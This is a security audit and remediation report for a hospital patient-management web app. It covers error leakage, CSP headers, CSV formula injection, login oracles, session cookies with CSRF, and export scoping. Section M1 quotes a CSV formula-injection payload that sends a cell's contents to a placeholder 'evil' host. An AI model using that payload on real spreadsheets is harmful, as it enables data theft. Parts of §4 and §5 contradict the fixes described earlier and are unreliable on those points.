# Flux Hospitalier — Security Release

**Date:** 2026-12-02
**Component:** `pm-server` / `pm-core` (Rust/Axum/sqlx) + embedded React SPA + PostgreSQL
**Scope:** Full-stack security audit (backend + frontend + transport) of the Plan Blanc victim
chain and dynamic JSONB fiche engine, followed by targeted remediation.
**Baseline commit:** `0334659` · **Suite:** 193 tests green (103 core + 77 server unit + 13 live
integration), zero new warnings.

---

## 1. Executive summary

The audit found **no critical** issues — no remote code execution, no SQL injection, no
unauthenticated data access, and no straightforward account takeover. Authentication, SQL,
file uploads and object-level authorization are soundly built (evidence in §4).

Exposure was concentrated in **missing transport/defense-in-depth controls** plus an
**information-disclosure** gap and a login **availability/enumeration** weakness. Every
release-relevant finding is now fixed: H1 (error leakage), H2 (security headers + a strict,
browser-verified CSP), M1 (CSV formula injection), M2 in full (login timing/existence oracle
**and** a per-source-IP throttle that neutralises the lockout-DoS), M3 in full — the 12-hour
session token no longer appears in the WebSocket URL (single-use, session-bound 30-second tickets)
**and** is no longer readable by script (moved to an `HttpOnly` `SameSite=Strict` cookie, with the
CSRF exposure that trade opens closed by a derived, echoed token; Bearer kept and preferred so
non-UI clients are unaffected) — and M4: bulk export is no longer a property of having a session.
It now requires an explicit `export_allowed` flag (deny-by-default, admins implicit) **and** stays
inside the caller's own unit scope, with the flag checked before the dataset name even resolves — and
its sibling, the patient *screen*, is closed too: `GET /api/patients` is now unit-scoped like the
export, with cross-unit reach moved to a separate, term-required, audited `/search` so admission keeps
working. What remains is low-priority hardening — all in §6.

**Risk verdict before fixes:** Moderate — needs fixes before release.
**Risk verdict after fixes:** Low — release-relevant items remediated and test-covered; residual
items are hardening/decisions documented in §6.

---

## 2. Findings and implemented solutions

### ✅ H1 — Raw database/internal error strings leaked to clients (HIGH — fixed)

- **Location:** `crates/pm-server/src/error.rs` (`impl From<sqlx::Error>` + `IntoResponse`).
- **Fail found:** Any `sqlx::Error` mapped to `ApiError::Internal(msg)` and `IntoResponse`
  returned `msg` verbatim to the browser. Confirmed live: a `"pool timed out…"` string reached a
  client. Raw DB errors name tables, columns, constraints and pool internals.
- **Impact:** Information disclosure — a free map of the schema to aim further attacks; a
  compliance concern for a health-adjacent system.
- **Solution implemented:** `IntoResponse` now logs the full detail with `tracing::error!` and
  returns a **generic** `"internal error"` message to the client while keeping the stable
  `"internal"` machine code the UI localizes on. Non-`Internal` variants (validation/conflict
  reasons the caller can act on) keep their message.
- **Also fixed (same class):** the export *preview* count path
  (`crates/pm-server/src/api/export.rs`, `count_rows`) dumped `format!("{e:?}")` /
  `e.to_string()` into a client-visible reason string. It now logs the real error and returns a
  stable `"could not count rows"`.
- **Verification:** `error::tests::internal_errors_never_leak_detail_to_the_client` builds an
  `Internal` error with sensitive text and asserts the response body contains neither the table
  name nor `"pool timed out"`; `client_errors_keep_their_message` guards the non-scrubbing of
  actionable errors.

### ✅ H2 — No HTTP security headers / CSP on any response (HIGH — fixed)

- **Location:** `crates/pm-server/src/main.rs` (router layers), `web.rs` (only Cache-Control /
  Content-Type were set).
- **Fail found:** Repository-wide search for CSP, `X-Frame-Options`, `X-Content-Type-Options`,
  `Strict-Transport-Security`, `Referrer-Policy`, `Permissions-Policy` returned **zero** matches.
  The TLS server served the SPA and JSON with none of them. Combined with the session token in
  `localStorage` (§6 M3) and no CSP, any future DOM-XSS would equal durable token theft; the
  app was also clickjackable.
- **Impact:** Facilitates UI-redress (the app performs bed/verrou and crisis actions); upgrades a
  future XSS to account takeover; weakens transport security despite TLS.
- **Solution implemented:** A `SetResponseHeaderLayer` per header applied to the whole router in
  `main.rs`, built from `web::security_headers(gtm_enabled)`:

  | Header | Value |
  |---|---|
  | `Content-Security-Policy` | see below (GTM-aware) |
  | `X-Frame-Options` | `DENY` |
  | `X-Content-Type-Options` | `nosniff` |
  | `Referrer-Policy` | `no-referrer` |
  | `Permissions-Policy` | `geolocation=(), camera=(), microphone=(), payment=(), usb=(), magnetometer=(), gyroscope=(), accelerometer=()` |
  | `Strict-Transport-Security` | `max-age=31536000; includeSubDomains` |

  CSP (`web::csp`): `default-src 'self'`; `script-src 'self'`; `style-src 'self'`;
  `img-src 'self' data: blob:`; `font-src 'self' data:`; `connect-src 'self' ws: wss:`;
  `object-src 'none'`; `base-uri 'self'`; `form-action 'self'`; `frame-ancestors 'none'`.
  **No `'unsafe-inline'` in the default (GTM-unset) policy.**

  **Verified against the real built bundle** (Chromium): serving `apps/ui/dist` with this
  exact policy, the SPA booted, the login screen rendered and styled, and the console showed
  **zero CSP violations**. The built `index.html` carries no inline script/style and React
  applies styles through the CSSOM (which CSP does not gate), so `'unsafe-inline'` is not
  required.

  When `gtm_id` is configured, only `script-src` regains `'unsafe-inline'` plus the GTM origins
  (`googletagmanager.com`, `*.google-analytics.com`, `stats.g.doubleclick.net`) — GTM's bootstrap
  is inline and `gtm.js` injects further inline scripts, which a nonce cannot cover without
  `strict-dynamic` (and `strict-dynamic` would make browsers ignore the app's own host-based
  module script and break the bundle). `style-src` stays `'self'` even with GTM on. This is
  documented in `web::csp` and pinned by tests.
- **Verification:** `web::tests::csp_blocks_framing_and_foreign_origin_without_gtm` (asserts no
  `'unsafe-inline'` and no analytics origin when GTM is unset),
  `csp_allows_gtm_origins_only_when_configured` (asserts GTM origins appear only when enabled and
  that `style-src` never widens),
  `security_headers_carry_the_anti_xss_and_clickjack_set`. Plus the live Chromium check above.

### ✅ M1 — CSV formula injection in export (MEDIUM — fixed)

- **Location:** `crates/pm-server/src/api/export.rs`, `cell()`.
- **Fail found:** `cell()` only CSV-quoted on `, " \n \r`. A cell beginning with `=`, `+`, `-`,
  `@`, tab or CR was written verbatim. User-controlled text (patient `notes`, victim
  corrections, names) that begins with a formula trigger executes when the CSV is opened in
  Excel/Sheets on the recipient's machine (e.g. `=HYPERLINK("http://evil/"&A1,"x")` exfiltrates
  another cell). Export is reachable by non-admin roles, so a low-privilege user can plant the
  payload for a higher-privilege recipient.
- **Solution implemented:** `cell()` now prefixes a leading `'` when the value begins with
  `= + - @ TAB CR` (before CSV quoting), forcing the cell to be read as literal text.
- **Verification:** `export::tests::formula_cells_are_neutralised` checks every trigger is
  neutralized and that ordinary text/numbers/dates are left untouched.

### ✅ M2 — Login availability / enumeration + per-IP throttle (MEDIUM/LOW — fixed)

- **Location:** `crates/pm-server/src/api/auth_routes.rs`, `login`; `auth.rs`.
- **Fail found:**
  1. **Username oracle by timing:** the unknown-user path returned before hashing, while a real
     account paid the full Argon2 cost — a reliable millisecond oracle enumerating valid
     usernames despite identical error text.
  2. **Username oracle by response:** a locked account returned `403 "account is locked until
     <exact-rfc3339>"`, confirming existence and leaking the unlock time.
- **Solution implemented:**
  1. Added `auth::dummy_verify()` — a lazily-minted constant hash that the unknown-user path now
     verifies against, so a missing account pays the same Argon2 work as a real one.
  2. Login now runs `verify_password` for **every** existing-account attempt **before** the lock
     check, so timing is uniform whether locked or not, and the locked path returns the same
     generic `401 "invalid username or password"` as a bad password (no existence/lock oracle).
     Lock state is still recorded in the audit log for operators.
- **Also fixed in this release — per-source-IP throttle (the remaining M2 piece):**
  A new `crate::throttle::LoginThrottle` (in-memory sliding window) is attached to `AppState`.
  The peer address is now available because both serve paths use
  `into_make_service_with_connect_info::<SocketAddr>()` and `login` takes `ConnectInfo`.
  Behaviour:
  - The throttle is checked **before any hashing**, so a password spray or a lockout-DoS is
    refused cheaply (`429 too_many_requests`, code `too_many_logins`) rather than burning an
    Argon2 hash per guess. This directly neutralises the account-lockout DoS: one source can no
    longer trip the per-account lockout across every account it can name.
  - **Failed** logins increment the per-IP window (unknown user, wrong password, and a locked
    account all count); a **successful** login clears that source's tally, so a ward behind a
    shared NAT that fat-fingered a few passwords is not one mistake from being cut off.
  - Config: `max_failed_logins_per_ip` (default **30**) and `login_throttle_minutes` (default
    **5**); `0` disables the throttle. Generous by design so real ward traffic never trips.
  - **Verification:** `throttle::tests::*` (opens at the limit not before; success clears;
    expired window restarts the count; `max == 0` disables). The 10 live integration tests
    (which log in repeatedly from one loopback address) still pass, confirming the throttle does
    not break normal flows.
- **Test-safe note:** the suite contains a single wrong-password assertion, far below the 30/5-min
  threshold, so the throttle never trips during `cargo test`.

### ✅ M3-A — Session token in the WebSocket URL (MEDIUM — fixed)

- **Location:** `crates/pm-server/src/ws.rs` (`upgrade_handler`), new
  `crates/pm-server/src/tickets.rs`, `crates/pm-server/src/api/auth_routes.rs`
  (`POST /api/auth/ws-ticket`), `apps/ui/src/hooks/useLive.ts`, `apps/ui/src/api.ts`.
- **Fail found:** a browser cannot set an `Authorization` header on a WebSocket handshake, so the
  **session token itself** travelled as `/ws?token=…`. A URL is the leakiest place a credential can
  be: every proxy, reverse proxy, CDN and load balancer between the ward terminal and the server logs
  full request lines; the browser keeps the URL in history; a `Referer` can carry it onward. The
  token is valid for `session_ttl_hours` (12), so every one of those copies was a live, long-lived
  credential.
- **Solution implemented:** the session token never enters a URL.
  1. `POST /api/auth/ws-ticket` (Bearer-authenticated) mints a **random 256-bit ticket**. The store
     keeps only `SHA-256(ticket) → (user_id, session_hash, deadline)` — the same reason the sessions
     table stores a hash and not the token, so a dump of this map hands out nothing usable.
  2. TTL `ws_ticket_ttl_seconds` (default **30**, config file layer). The client mints immediately
     before dialling, so the window only has to cover a round trip.
  3. **Single-use by construction:** `redeem()` removes the entry *before* examining it, so two
     concurrent handshakes cannot both spend one ticket, and an expired ticket is cleaned up on the
     attempt rather than lingering.
  4. **Bound to the session that minted it.** The handshake re-checks the stored `session_hash`
     against the `sessions` table, so a logout or a revocation between mint and dial closes the door
     instead of being ridden through on the ticket. The redeemed `user_id` must also match.
  5. **The old `?token=` form is refused outright**, not silently accepted. A valid session is not
     enough — the *form* of the credential is what is rejected, which is what keeps the long-lived
     token out of logs for good rather than by convention.
  6. The UI (`useLive.ts`) now mints a ticket on every (re)connect. A `401` on the mint clears the
     stored token and stops retrying, so a logged-out app does not spin against the endpoint.
- **Residual, accepted:** a ticket captured from a proxy log in its ≤30s window could open a socket
  *if* the real client has not spent it first. It cannot be reused, cannot authenticate any ordinary
  API call, and dies in seconds — versus a 12-hour token. This is the intended trade.
- **Verification (live integration, real binary + real DB):** `permission_doors_hold` now asserts
  `/ws` → 401; `/ws?ticket=not-a-real-ticket` → 401; anonymous `POST /api/auth/ws-ticket` → 401;
  `/ws?token=<valid session token>` → **401** (the old path is closed); a minted ticket → **101**;
  the same ticket replayed → **401**; and the ticket used as a Bearer credential on `/api/auth/me`
  → **401** (it is scoped to the handshake and nothing else).
- **Verification (real browser, Chromium, against the running server):** logged in as `admin` and
  read the network log — `POST /api/auth/ws-ticket` → 200, then
  `ws://…/ws?ticket=dc4f…` → **101 Switching Protocols**, with **no `?token=` in any request URL**
  and **zero console messages / zero CSP violations**.

### ✅ Found while testing M3 — forged session token answered 404 instead of 401 (LOW/MEDIUM — fixed)

- **Location:** `crates/pm-server/src/auth.rs`, `load_by_hash` (was `load_by_token`).
- **Fail found:** a missing session row went through `ApiError::required(row, "session")`, which is
  `NotFound` → **HTTP 404**. The frontend (`apps/ui/src/api.ts`) clears the stored token **only on
  401**. So a token whose session row had been purged — or one simply forged — left the UI holding a
  dead credential that failed *every* subsequent call with "session was not found" instead of
  bouncing the operator to the login screen. (The revoked and expired paths were already 401; only
  the absent-row path was wrong.)
- **Solution implemented:** an absent session row is an **authentication failure**, not a missing
  resource — `Unauthorized("this session is not valid")`. Every bad-token path now answers 401
  uniformly, so the client reliably drops the credential and re-authenticates.
- **Verification:** the M3 test above asserts a ticket used as a Bearer token on `/api/auth/me`
  returns 401 (it previously returned 404, which is how this surfaced).

### ✅ M3-B — Session credential readable by script (`localStorage`) (MEDIUM — fixed)

- **Location:** `crates/pm-server/src/auth.rs` (cookie/CSRF core),
  `crates/pm-server/src/api/auth_routes.rs` (login/logout/me),
  `crates/pm-server/src/state.rs` + `main.rs` (`serving_tls`),
  `apps/ui/src/api.ts`, `Login.tsx`, `App.tsx`.
- **Fail found:** the session token lived in `localStorage` under `pm.token` and was replayed as
  `Authorization: Bearer …`. `localStorage` is fully readable by any script on the origin, so a
  single XSS — however unlikely behind the shipped CSP — walks away with a credential valid for
  `session_ttl_hours` (12) and usable against the whole API.
- **Impact:** XSS ⇒ full session hijack for up to 12 hours, from any workstation, with the victim's
  real role and unit scope. Durable: it survives closing the tab.
- **Solution implemented — the session moved to an `HttpOnly` cookie, with the CSRF exposure that
  trade-off opens closed deliberately rather than hoped away:**
  1. **`pm_session` cookie** on login: `Path=/; HttpOnly; SameSite=Strict; Max-Age=<ttl>`.
     `HttpOnly` is the point — script cannot read the credential, so the XSS-read path is gone, and a
     refresh still keeps the session on a shared ward terminal (the original reason `localStorage`
     was chosen). The name deliberately avoids `session`/`JSESSIONID`/`PHPSESSID`, which announce the
     stack before a request is even answered.
  2. **`Secure` follows the real transport, not the config wish.** `AppState` gained `serving_tls`
     (`config.tls && !plain_http`). Setting `Secure` on a `serve --http` run makes the browser
     silently discard the cookie and locks *everybody* out — so the flag tracks what is actually
     running.
  3. **CSRF is enforced on the cookie path only, and it is derived, not stored:**
     `csrf_token = SHA-256("flux-hospitalier:csrf:v1:" ‖ session_token)`. Domain-separated, so it is
     neither the session token nor its bare hash; recomputed server-side per request from the cookie
     just read. No DB column, no second cookie, no state that can drift. Handing it to the browser
     costs nothing even though script can read it — which is exactly what a CSRF token is allowed to
     look like.
  4. **The rule:** a cookie-authenticated **state-changing** request (not GET/HEAD/OPTIONS) must echo
     `X-CSRF-Token` matching the derived value, compared with `constant_eq` — length checked first,
     then every byte examined regardless of where they differ, so a correct-prefix request is not
     answered measurably sooner. A missing or wrong token is `403` with the same shape; the response
     does not tell an attacker how close they got.
  5. **Bearer is exempt and preferred.** A browser will not attach an `Authorization` header to a
     cross-site request on its own, so that transport has *no* CSRF exposure and needs no token.
     `present_credential()` prefers Bearer when both are present, so **a stray cookie can never shadow
     the credential the caller actually presented.** This is the "keep both during transition"
     decision: the UI rides the cookie, every non-UI client keeps working over Bearer, and Bearer can
     be dropped later without touching the security model.
  6. **Logout clears the cookie with the same `Path`/`SameSite` identity it was set with.** A cookie
     is identified by that pair; a mismatched clear silently removes nothing and leaves the terminal
     carrying a credential it believes is live.
  7. **`/api/auth/me` re-issues the CSRF token**, so a terminal that lost its local copy (cleared
     storage, a second tab) recovers it from the session it already holds instead of being bounced
     to the login screen for nothing.
  8. **Frontend:** `pm.token` is gone; only `pm.csrf` remains. `api.ts` sends `x-csrf-token` on
     writes and `credentials: 'same-origin'`; `photoBlobUrl` / `exportBlobUrl` no longer hand-build
     an auth header — the browser attaches the credential itself.
- **Found while verifying this:** the startup gate in `App.tsx` was `if (!getCsrf()) return`, which
  made the `/me` recovery path **unreachable** — a cleared `pm.csrf` meant the app never called
  `/api/auth/me` and bounced to login, defeating point 7 entirely (browser test showed `meCalled: 0`).
  The gate is removed: the app now always asks `/me`, because with an `HttpOnly` cookie the app
  *cannot* inspect its own session — trying is the only way to know.
- **Verification (live integration, real binary + real DB)** —
  `cookie_session_requires_the_csrf_echo_and_bearer_does_not`: asserts the issued cookie is
  `HttpOnly` + `SameSite=Strict` + `Path=/` + non-zero `Max-Age` and carries no `Secure` on an HTTP
  run; the CSRF token is neither the session token nor `sha256(session)`; a cookie-only GET works and
  re-issues the same CSRF token; a cookie POST with **no** token → **403**; with a **wrong** token →
  **403**; with the **right** token → **200** and a real ticket; Bearer POST with no CSRF → **200**;
  Bearer + stray cookie → **200** (Bearer wins); logout clears with `Max-Age=0` and the same
  `Path`/`SameSite`; and the old cookie is then dead → **401**.
- **Verification (real browser, Chromium, against the running server):**
  - After login, `localStorage` keys are `["pm.csrf"]` — **`pm.token` is gone** — and
    `document.cookie === ""` while the `cookie` request header is present (**HttpOnly proven**; the
    browser's tool redacts cookie values, so the flags themselves are asserted from the Rust test).
  - `POST /api/auth/ws-ticket` carries `x-csrf-token`, **no `authorization` header**, and returns 200;
    `ws://…/ws?ticket=…` → **101**.
  - **CSRF matrix driven from the live page** (same-origin fetch, cookie auto-attached):
    POST with no CSRF → **403** · POST with wrong CSRF → **403** · POST with correct CSRF → **200**
    (ticket minted) · GET with no CSRF → **200**.
  - **Session recovery:** `localStorage.clear()` → reload → `/api/auth/me` called once → CSRF
    restored (64 chars) → logged-in shell rendered at `#/lits/cockpit`, `document.cookie` still `""`,
    **zero console messages**.
  - Zero CSP violations throughout.

### ✅ M4 — Export was a property of having a session, not a granted privilege (MEDIUM/HIGH — fixed)

- **Location:** `crates/pm-server/migrations/20261202000001_export_allowed.sql`,
  `crates/pm-server/src/auth.rs` (`AuthUser.export_allowed`, `may_export()`),
  `crates/pm-server/src/api/export.rs` (gate on `registry()` + `export()`, `patients` scoping),
  `crates/pm-server/src/api/admin.rs` (`PUT /api/admin/users/{id}/export`),
  `apps/ui/src/pages/Admin.tsx`, `apps/ui/src/api.ts`, `apps/ui/src/types.ts`, 7 locale files.
- **Requirement (as stated):** *"M4 is based on user access. A user should be granted down from
  hospital to unit access."* and *"M4 cannot export if he has no access and flag export allowed and
  can only export based on user access not other records from units he is not allowed."* Two
  conditions, both of which must hold: an explicit **export-allowed flag**, and an export **bounded
  by the caller's own unit access** — never records from units the caller was not given.
- **Fail found:** neither condition existed. `GET /api/export/<dataset>` required only a valid
  session. The export tab was hidden behind the admin role **in the UI**, while the endpoint answered
  for any authenticated account — a `viewer` on one ward could request `patients`, `stays`,
  `transports`, `repas`, `plan_blanc_victims` and receive the **hospital-wide** file, because
  `patients` was `scoped: false` and the unscoped datasets were reachable by anyone. The
  `?units=<uuid>` narrowing parameter was the only scope, and it was optional.
- **Impact:** bulk PII egress by any session. Not a screen-level leak — a CSV, taken out of the
  building, sorted and forwarded. The UI hiding the tab is exactly the class of control that is not a
  control: it governs what a careful user sees, not what a determined one can ask for.
- **Solution implemented — two independent controls, both server-side:**
  1. **The flag.** `users.export_allowed boolean NOT NULL DEFAULT false`. **Deny-by-default**, and
     deliberately so: a flag that has to be switched *on* to leak is a flag that can be enumerated
     and audited; one that has to be switched *off* is a list you have already forgotten someone on.
     Every existing account — including all seeded demo accounts — comes back `false` after the
     migration, so an upgraded deployment exports **nobody** until an administrator decides
     otherwise. That silence is the feature working.
  2. **Admins hold it implicitly.** `AuthUser::may_export()` is `is_admin() || export_allowed` —
     the same implicit-admin rule the module registry already uses. Admins are the ones who hand the
     flag out; making them ask for it protects nothing and risks locking the operator out of their own
     box.
  3. **The gate runs *before* the dataset name is resolved,** on **both** entry points —
     `GET /api/export` (the registry: every dataset name plus a row count, i.e. a map of the
     hospital's contents) and `GET /api/export/<name>`. Without that ordering, "403 on `patients`,
     400 on `patientz`" is a free enumeration of the registry for someone who was never let in.
  4. **Scope still decides the size.** The flag says *whether*; `visible_units()` still says *how
     much*. A granted `unit_coordinator` scoped to CAR+MED exports CAR+MED and nothing else — the
     existing narrowing logic (`?units=` outside the caller's scope → 403) is untouched, so granting
     the flag cannot widen anyone's reach.
  5. **`patients` is now a scoped dataset** (`scoped: true`). The identity table has no unit column,
     so the link runs through stays: **a patient is in your file if they have any stay in a unit you
     can see** — `WHERE $1::uuid[] IS NULL OR EXISTS (SELECT 1 FROM stays ps WHERE ps.patient_id =
     p.id AND ps.unit_id = ANY($1))`. Every stay status counts, cancelled included: the question is
     whether this patient was ever on your ward's books, not whether the episode completed. A
     patient with **no stays at all** is therefore absent from a unit-scoped caller's export — no
     unit grants them. Admins (`$1 IS NULL`) still see the whole registry. The header shape was left
     alone on purpose: `patients` is in `IMPORTABLE`, so its columns must round-trip.
  6. **The grant route** — `PUT /api/admin/users/{id}/export {allowed:bool}`, admin-only, audited
     as `user.export.granted` / `user.export.revoked`. It **refuses to write the flag on an admin
     (400)** rather than let an administrator believe they revoked a colleague's export when they
     in fact revoked nothing. If an account must not be able to export, it must not be an admin.
     The change lands on the caller's **very next request**: `AuthUser` is read from the database
     per request, so there is no cached copy for a revoked account to keep riding on. (A download
     already in flight is past the gate and cannot be recalled.)
  7. **Account creation** carries `export_allowed` (`#[serde(default)]` → off), so a new ward
     account does not arrive with bulk egress attached to it, and the value is audited at creation.
  8. **UI:** the users table gained an "Export autorisé" column. It is a checkbox rather than a
     badge because it is meant to be changed there. The admin row renders **checked and disabled**
     with a tooltip saying why — a checkbox that appeared to uncheck itself would be a lie about what
     was revoked. Three new keys (`admin.users.export`, `exportHint`, `exportAdminImplicit`) shipped
     in all 7 locales.
- **Note on the two different `export_allowed` values:** `/api/admin/users` returns the **raw**
  column (so `admin` reads `false` there — the column really is false), while
  `CurrentUser.export_allowed` is the **effective** answer from `may_export()` (so `admin` reads
  `true` — the capability really is there). The UI reconciles them as `checked={isAdmin || allowed}`.
  Reporting only the raw column would show an administrator as unable to export; reporting only the
  effective value would hide what the column actually says.
- **Verification (live integration, real binary + real DB)** —
  `export_requires_the_flag_and_stays_inside_the_units_you_were_given`: a fresh `car-coord` gets
  **403** on `/api/export`, `/api/export/patients` and `/api/export/stays`; **403** (not 400) on a
  nonexistent dataset name, proving the flag is checked before resolution; `admin` reaches the
  registry with nothing granted. Two patients are created and admitted — one to CAR, one to PED.
  After `PUT …/export {allowed:true}` → 200, the coordinator's `patients` CSV **contains** the CAR
  reference and **must not contain** the PED one; asking for PED by name (`?units=<ped>`) → **403**;
  narrowing to CAR → 200 and still no PED row; the admin export contains **both**, proving the
  exclusion came from the scope and not from a query that returns nothing. A coordinator cannot
  self-grant → **403**. Revoking → 200 and the **next** request is 403 again. Writing the flag on an
  admin → **400**. Both grant and revoke leave an audit row.
- **Verification (real browser, Chromium, against the running server):** the "Export autorisé"
  column renders; the `admin` row is **checked + disabled** with the implicit-admin tooltip; every
  other account is unchecked; clicking `car-coord`'s checkbox issues the `PUT` and returns
  `export_allowed: true`; after a **full page reload** — table rendered purely from server state —
  `car-coord` is checked, `admin` checked + disabled, `viewer` unchecked. Zero CSP violations.

### ✅ M4 sibling — the patient *screen* was hospital-wide (`patients.rs list`) (MEDIUM — fixed)

- **Location:** `crates/pm-server/src/api/patients.rs` (`list`, new `search`, shared
  `collect_matches` / `patients_with_stay_in` / `patient_view`), `apps/ui/src/api.ts`.
- **Fail found:** the M4 flag closed the *export*, but the **screen** was the same bulk-PII door
  wearing different clothes — `GET /api/patients` ignored `_user` entirely and returned the whole
  identity table to **any** session. A ward-scoped `viewer` or `unit_coordinator` could page the
  entire hospital's patients (name, birth_date, sex, phone, notes) with a single unauthenticated-of-
  scope request, silently and with no audit. Hiding the tab behind a role, or scoping only the CSV,
  left the directory wide open.
- **Impact:** unbounded, unlogged enumeration of all patient PII by the low-privilege accounts that
  M4 had just locked out of export. Fixing the export while leaving the screen open would have moved
  the leak, not closed it.
- **The tension, and how it is resolved:** the patient picker is a **required** part of admission — a
  coordinator searching for someone to admit must find them *before* they have a stay in any unit.
  Blanket-scoping the directory would make a brand-new arrival un-findable and break admission. The
  resolution is two reads with different contracts, so the same M4 rule can apply without breaking the
  workflow:
  1. **`GET /api/patients` — the directory, now unit-scoped.** `visible_units()` is applied exactly
     as the export applies it: a patient is in your directory iff they have **any stay (any status)
     in a unit you can see**. Admins and bed managers (`visible_units → None`) see everyone; a CAR/MED
     coordinator sees CAR/MED. Screen and export now agree again — one rule, one meaning.
  2. **`GET /api/patients/search?q=…` — the cross-unit lookup, deliberately *not* scoped, kept
     narrow three ways:** a concrete term is **required** (a blank or whitespace-only query is
     `400`, so it is a lookup and not an enumeration — you cannot call it and get everybody); the
     result is capped tighter than the directory (default 50, max 200); and **every call is audited**
     as `patient.search` with the term and the hit count. That audit is the whole reason crossing
     units is acceptable: the bounded surface is silent, the crossing surface is *watched* — an
     account that walks the hospital name by name leaves a trail naming the account, the term and the
     count. This is the accountability the open directory never gave.
  3. **`GET /api/patients/{id}` is deliberately left unscoped** (documented at the function): the id
     is a UUIDv7, so it is not an enumeration channel — you only ever hold an id you obtained
     legitimately (your scoped list, an audited search, or a stay/booking that already names the
     patient). Scoping it would break admission outright (you find the arrival, the picker hands you
     the id, and then you cannot open them). The object-level checks that matter live on the write
     endpoints that consume the id.
  4. **Frontend:** `api.patients(q)` now routes an **empty** query to the scoped directory and a
     **typed term** to the audited search. Every picker in the app (Entries, Negotiation, transport)
     already gates on ≥2 chars, so admission/booking searches take the audited cross-unit path, while
     the one empty-query loader (Plan Blanc fiches) is an unscoped role and still sees everything it
     needs. No picker had to change; the security contract lives in one function.
- **Verification (live integration, real binary + real DB)** —
  `the_patient_directory_is_scoped_and_the_cross_unit_lookup_is_audited`: three patients (a CAR stay,
  a PED stay, and one with no stay). `car-coord`'s directory contains the CAR patient and **not** the
  PED or the no-stay patient; `GET /api/patients?q=<PED>` still excludes it (a directory query filters
  *inside* the scope, it does not cross); `GET /api/patients/search?q=<PED>` **finds it**;
  `search?q=<no-stay>` **finds it** (the admission case); `search` with no term and with whitespace →
  **400**; the admin directory contains **all three** including the no-stay patient; and both
  cross-unit searches leave `patient.search` audit rows with their terms.
- **Verification (real browser, Chromium, against the running server):** logged in as `car-coord`,
  the directory (`/api/patients`) returns **7** patients while `admin`'s returns **154** (the scoped
  gap is the whole point); the empty-directory search `search?q=a` returns **50** and
  `search?q=100` returns results, **7 of which are not in the coordinator's directory** at all
  (other units: `P-1007/1009/1008`, `PB4-100`…), and `search?q=SF-` finds a **no-stay brand-new**
  patient that the scoped directory cannot show. `search` with no term and with `%20%20` → **400**.
  The real Entries picker ("Choisir un patient") fires `GET /api/patients/search?q=100 → 200` on
  typing, proving the shipped code path is the audited one. Admin's directory contains both the
  out-of-unit `P-1007` and the no-stay `SF-01a23c00`. Zero CSP violations.

---

## 3. Settings / transport checklist (post-fix)

| Control | Before | After |
|---|---|---|
| TLS | on (internal CA) | unchanged |
| HSTS | ❌ | ✅ `max-age=31536000; includeSubDomains` |
| CSP | ❌ | ✅ strict, **no `'unsafe-inline'` by default** (GTM opt-in widens `script-src` only — see §2 H2) |
| X-Frame-Options | ❌ | ✅ `DENY` |
| X-Content-Type-Options | ❌ | ✅ `nosniff` |
| Referrer-Policy | ❌ | ✅ `no-referrer` |
| Permissions-Policy | ❌ | ✅ locked down |
| Error verbosity | ❌ leaks `sqlx::Error` | ✅ generic to client, detail to logs |
| CSV formula guard | ❌ | ✅ neutralized on export |
| Login timing/existence oracle | ❌ | ✅ closed |
| Per-IP login throttle | ❌ | ✅ failures-per-source window, `429` on trip (default 30/5min) |
| CORS | ⚠️ `Any` origin/methods/headers | unchanged (no `allow_credentials`, Bearer auth — not credential-riding; backlog §6) |
| Session token in WS URL | ❌ `/ws?token=<12h token>` | ✅ single-use 30s ticket; `?token=` refused outright (M3-A) |
| Session credential storage | ❌ `localStorage` `pm.token` (script-readable) | ✅ `HttpOnly` cookie `pm_session`; only the derived CSRF token stays in storage (M3-B) |
| Cookie flags | n/a | ✅ `HttpOnly` · `SameSite=Strict` · `Path=/` · `Max-Age=<ttl>` · `Secure` when actually serving TLS |
| CSRF protection | n/a (Bearer had none by design) | ✅ derived token + `X-CSRF-Token` echo on every cookie-authenticated write; Bearer exempt |
| Bulk export egress | ❌ any valid session could pull any dataset | ✅ explicit `export_allowed` flag (deny-by-default) **and** unit scope, both server-side (M4) |
| `patients` export scope | ❌ `scoped: false` — whole registry to anyone | ✅ `scoped: true` via stays (`EXISTS … unit_id = ANY(visible)`) (M4) |
| Patient **screen** (`GET /api/patients`) | ❌ whole registry to any session, no audit | ✅ scoped by `visible_units`; cross-unit reach moved to an audited `/search` (required term) |
| Export registry enumeration | ❌ 400/403 ordering leaked dataset names | ✅ flag checked before the name is resolved — uniform 403 (M4) |
| Bad-token status code | ❌ 404 on absent session (UI never clears the token) | ✅ uniform 401 |
| Admin gating | ✅ `Role::Admin` | unchanged (verified) |
| Audit logging | ✅ | unchanged |

---

## 4. Verified clean (no action — audit evidence)

- **No SQL injection.** All `sqlx::query`/`query_as` are static strings with `$n` binds. Export
  composes only `&'static str` templates with bind parameters (`AssertSqlSafe` correctly
  justified). Dynamic-looking pieces (`count(*) FROM ({static})`, the services CTE) never carry
  caller input.
- **No frontend XSS sinks.** Search for `dangerouslySetInnerHTML`, `.innerHTML`,
  `insertAdjacentHTML`, `outerHTML`, `document.write`, `eval(`, `new Function(` → **no matches**.
  The JSONB `FormRenderer` renders values through React (auto-escaped).
- **Authentication.** Argon2id (RFC 9106 params), opaque random session tokens with the SHA-256
  hash stored server-side (a DB leak ≠ live sessions), server TTL, role ladder + `module_access`
  grants enforced server-side.
- **Object-level authorization.** `get_photo` resolves `stored_name → order → unit` and calls
  `check_order_access` (not just route auth); uploads mint random hex names and shape-check reads
  (`uploads.rs`), so path traversal does not arise.
- **Import.** `Role::Admin` only, dry-run by default, all-or-nothing, fully parameterized.
- **Admin gating is per-handler and consistent.** `admin.rs`/`import.rs`/`forms.rs`/policy writes
  all `require(Role::Admin)`; `victim.rs` gates via `require_member`/`require_supervision`/
  `require_recoupement`. `create_user` validates the role against a closed allowlist — no
  mass-assignment privilege escalation.
- **GTM injection is boundary-validated.** `validate_gtm_id` accepts only `GTM-` + uppercase
  alphanumerics, so `inject_gtm` is not an HTML/JS injection point.
- **WebSocket broadcast carries no PII.** Events are cache-invalidation signals (`{}` or
  `{ "patient_id": … }`); token verified before upgrade; `TraceLayer` logs path only (no
  `?token=` in access logs). CSRF token not required: Bearer auth, no cookies, no
  `allow_credentials`.

---

## 5. Files changed in this release

| File | Change |
|---|---|
| `crates/pm-server/src/error.rs` | Scrub `Internal` detail to a generic client message (detail → logs); add `TooManyRequests` variant. +2 tests. |
| `crates/pm-server/src/api/export.rs` | Neutralize CSV formula cells; stop leaking raw errors in count preview. +1 test. |
| `crates/pm-server/src/web.rs` | `csp()` (strict, GTM-aware) + `security_headers()`. +3 tests. |
